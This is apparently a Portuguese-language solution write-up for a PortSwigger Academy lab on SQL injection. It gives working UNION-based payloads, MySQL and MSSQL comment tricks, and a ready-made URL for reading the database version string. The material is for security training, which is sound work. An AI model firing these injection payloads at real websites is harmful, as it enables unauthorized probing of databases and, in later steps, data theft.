# Lab 08 — SQL injection attack, querying the database type and version on MySQL and Microsoft

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft
**Categoria:** SQL Injection

## Objetivo
Exibir a string de versão do banco de dados MySQL (ou Microsoft SQL Server) usando um UNION attack.

## Vulnerabilidade
O parâmetro `category` é vulnerável a SQL injection em um banco MySQL. No MySQL, o caractere de comentário `--` deve ser seguido de um espaço (`-- `), mas em URLs isso pode causar problemas. O caractere `#` funciona como comentário de linha no MySQL e é mais confiável em alguns contextos. A variável de sistema `@@version` está disponível tanto no MySQL quanto no Microsoft SQL Server.

## Passos para resolver
1. Confirme o número de colunas (são 2), usando `#` como comentário no MySQL:
   ```sql
   ' UNION SELECT NULL,NULL#
   ```
   Ou usando `-- -` (espaço + traço para garantir o espaço após `--`):
   ```sql
   ' UNION SELECT NULL,NULL-- -
   ```
2. Confirme que ambas as colunas aceitam texto:
   ```sql
   ' UNION SELECT 'a','b'#
   ```
3. Execute a query de versão.

## Payload
```sql
' UNION SELECT 'a',@@version#
```

Alternativa (versão na 1ª coluna):
```sql
' UNION SELECT @@version,NULL#
```

URL com payload:
```
/filter?category=Gifts'+UNION+SELECT+'a',@@version#
```

Diferença entre MySQL e Microsoft SQL Server:
| Banco | Query de versão | Comentário preferido |
|---|---|---|
| MySQL | `SELECT @@version` | `#` ou `-- ` |
| Microsoft SQL Server | `SELECT @@version` | `--` ou `/* */` |

## Por que funciona
- `@@version` é uma variável de sistema disponível tanto no MySQL quanto no Microsoft SQL Server.
- A resposta exibirá a string de versão do MySQL, algo como: `8.0.32-0ubuntu0.20.04.2`.
- O `#` como comentário é exclusivo do MySQL — no Microsoft usa-se `--`.
- A diferença nos comentários é crucial: um payload que funciona no MySQL pode falhar no Microsoft SQL Server e vice-versa.
- Identificar o banco antes de explorar evita payloads incorretos nas etapas subsequentes.
